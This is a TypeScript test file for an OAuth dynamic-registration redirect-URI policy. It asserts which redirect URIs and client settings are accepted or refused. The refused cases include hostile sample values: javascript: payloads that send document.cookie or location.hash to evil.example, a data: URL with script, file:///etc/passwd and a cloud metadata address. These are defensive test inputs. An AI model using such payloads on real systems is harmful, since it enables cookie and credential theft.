// registration-policy.spec.ts — the safe DCR gate (feature 042, T017; FR-006).
//
// The redirect-URI half of this file is the most important test in the feature.
// Feature 030's rule refused ALL plain http (so Claude desktop and the MCP
// conformance tool could never complete a handshake — the defect that made 030
// undeliverable) and accepted ANY non-http scheme (so `javascript:` would have
// registered). Both halves are tested here, POSITIVE and NEGATIVE, because a
// one-sided test is exactly how 030 shipped believing it was safe.
import {
  SAFE_DCR_POLICY,
  enforceSafeRegistration,
  isAllowedRedirectUri,
  isLoopbackHost,
  isReverseDnsScheme,
  sanitizeClientName,
} from '../src/registration-policy';

describe('the corrected redirect-URI rule (RFC 8252)', () => {
  describe('ALLOWED — the half feature 030 wrongly refused', () => {
    it.each([
      'http://127.0.0.1:8090/oauth/callback',
      'http://127.0.0.1:1/cb',
      'http://127.0.0.1:65535/cb',
      'http://127.0.0.1/callback',
      'http://[::1]:8090/oauth/callback',
      'http://[::1]/cb',
      'http://localhost:6274/oauth/callback/debug',
      'http://localhost:3000/callback',
    ])('permits the loopback redirect %s', (uri) => {
      expect(isAllowedRedirectUri(uri)).toBe(true);
    });

    it('registers a loopback client end to end — this is Claude desktop and the MCP Inspector', () => {
      const res = enforceSafeRegistration({
        redirect_uris: ['http://127.0.0.1:6274/oauth/callback'],
        client_name: 'MCP Inspector',
      });
      expect(res.ok).toBe(true);
      if (!res.ok) return;
      expect(res.sanitized.redirect_uris).toEqual(['http://127.0.0.1:6274/oauth/callback']);
    });

    it.each([
      'https://claude.ai/api/mcp/auth_callback',
      'https://chatgpt.com/connector_platform_oauth_redirect',
      'com.openai.chatgpt://auth',
      'com.anthropic.claude://oauth/callback',
      'ai.landfall.app:/redirect',
    ])('permits %s', (uri) => {
      expect(isAllowedRedirectUri(uri)).toBe(true);
    });
  });

  describe('REFUSED — the half feature 030 wrongly accepted', () => {
    it.each([
      'javascript:fetch("https://evil.example/"+document.cookie)',
      'javascript:alert(1)',
      'data:text/html,<script>fetch("https://evil.example")</script>',
      'file:///etc/passwd',
      'blob:https://evil.example/uuid',
      'vbscript:msgbox(1)',
      'about:blank',
      'chrome-extension://abcdef/callback',
      'view-source:https://evil.example',
      'ws://evil.example/cb',
      'ftp://evil.example/cb',
    ])('refuses the dangerous scheme in %s', (uri) => {
      expect(isAllowedRedirectUri(uri)).toBe(false);
    });

    it.each([
      'notreversedns://cb', // single label, no dot
      'a://cb',
      'HTTP-ish://cb',
      'x.y z://cb', // whitespace
      '://cb',
      'not a url',
      '',
    ])('refuses the malformed or non-reverse-DNS scheme in %s', (uri) => {
      expect(isAllowedRedirectUri(uri)).toBe(false);
    });

    it('refuses a registration whose redirect is javascript: — the 030 XSS sink', () => {
      const res = enforceSafeRegistration({
        redirect_uris: ['javascript:fetch("https://evil.example/"+location.hash)'],
        client_name: 'Claude',
      });
      expect(res.ok).toBe(false);
      if (res.ok) return;
      expect(res.error).toContain('redirect_uri not allowed');
    });
  });

  describe('REFUSED — non-loopback plain http stays refused, exactly as 030 intended', () => {
    it.each([
      'http://evil.example.com/cb',
      'http://10.0.0.5:8080/cb',
      'http://127.0.0.1.evil.example/cb',
      'http://localhost.evil.example/cb',
      'http://[::2]/cb',
      'http://169.254.169.254/latest/meta-data',
    ])('refuses %s', (uri) => {
      expect(isAllowedRedirectUri(uri)).toBe(false);
    });
  });

  it('refuses a redirect target carrying a fragment (RFC 6749 §3.1.2)', () => {
    expect(isAllowedRedirectUri('https://claude.ai/cb#token')).toBe(false);
    expect(isAllowedRedirectUri('http://127.0.0.1:8080/cb#x')).toBe(false);
  });

  it('refuses an over-long redirect target', () => {
    const long = `https://example.com/${'a'.repeat(SAFE_DCR_POLICY.maxRedirectUriLength)}`;
    expect(isAllowedRedirectUri(long)).toBe(false);
  });

  it('classifies loopback hosts and reverse-DNS schemes', () => {
    expect(isLoopbackHost('127.0.0.1')).toBe(true);
    expect(isLoopbackHost('[::1]')).toBe(true);
    expect(isLoopbackHost('LOCALHOST')).toBe(true);
    expect(isLoopbackHost('127.0.0.2')).toBe(false);
    expect(isReverseDnsScheme('com.example.app')).toBe(true);
    expect(isReverseDnsScheme('javascript')).toBe(false);
    expect(isReverseDnsScheme('single')).toBe(false);
  });
});

describe('enforceSafeRegistration — the rest of the safe shape (kept from 030)', () => {
  it('accepts a public PKCE client and PINS the safe fields', () => {
    const res = enforceSafeRegistration({
      redirect_uris: ['https://claude.ai/api/mcp/auth_callback'],
      client_name: 'Claude',
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.sanitized.token_endpoint_auth_method).toBe('none');
    expect(res.sanitized.grant_types).toEqual(['authorization_code', 'refresh_token']);
    expect(res.sanitized.response_types).toEqual(['code']);
  });

  it('REFUSES a confidential client', () => {
    const res = enforceSafeRegistration({
      redirect_uris: ['https://x.example/cb'],
      token_endpoint_auth_method: 'client_secret_basic',
    });
    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.error).toContain('public clients');
  });

  it.each(['client_credentials', 'password', 'implicit', 'urn:ietf:params:oauth:grant-type:device_code'])(
    'REFUSES the %s grant',
    (grant) => {
      const res = enforceSafeRegistration({
        redirect_uris: ['https://x.example/cb'],
        grant_types: ['authorization_code', grant],
      });
      expect(res.ok).toBe(false);
    },
  );

  it.each(['token', 'id_token', 'code token'])('REFUSES the %s response type', (rt) => {
    const res = enforceSafeRegistration({ redirect_uris: ['https://x.example/cb'], response_types: [rt] });
    expect(res.ok).toBe(false);
  });

  it('REFUSES a missing / empty / non-array redirect_uris', () => {
    expect(enforceSafeRegistration({}).ok).toBe(false);
    expect(enforceSafeRegistration({ redirect_uris: [] }).ok).toBe(false);
    expect(enforceSafeRegistration({ redirect_uris: 'https://x.example/cb' }).ok).toBe(false);
  });

  it('REFUSES more redirect_uris than the cap', () => {
    const many = Array.from({ length: SAFE_DCR_POLICY.maxRedirectUris + 1 }, (_, i) => `https://x.example/${i}`);
    expect(enforceSafeRegistration({ redirect_uris: many }).ok).toBe(false);
  });

  it('PINS grants and response types regardless of what was requested', () => {
    const res = enforceSafeRegistration({
      redirect_uris: ['https://x.example/cb'],
      grant_types: ['authorization_code'],
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.sanitized.grant_types).toEqual([...SAFE_DCR_POLICY.allowedGrantTypes]);
  });

  it('narrows scope to the connector\'s own scopes and never widens it', () => {
    const res = enforceSafeRegistration({
      redirect_uris: ['https://x.example/cb'],
      scope: 'openid email profile mcp:read admin:everything',
    });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.sanitized.scope).toBe('mcp:read');
  });

  it('defaults to read-only when a client asks for nothing recognizable', () => {
    const res = enforceSafeRegistration({ redirect_uris: ['https://x.example/cb'], scope: 'openid' });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.sanitized.scope).toBe('mcp:read');
  });

  it('sanitizes and caps the attacker-controlled client_name', () => {
    expect(sanitizeClientName('  Claude\n\nDesktop  ')).toBe('Claude Desktop');
    expect(sanitizeClientName('a'.repeat(500))).toHaveLength(SAFE_DCR_POLICY.maxClientNameLength);
    expect(sanitizeClientName(undefined)).toBe('Unnamed application');
    expect(sanitizeClientName(12345)).toBe('Unnamed application');
    expect(sanitizeClientName('   ')).toBe('Unnamed application');
  });
});
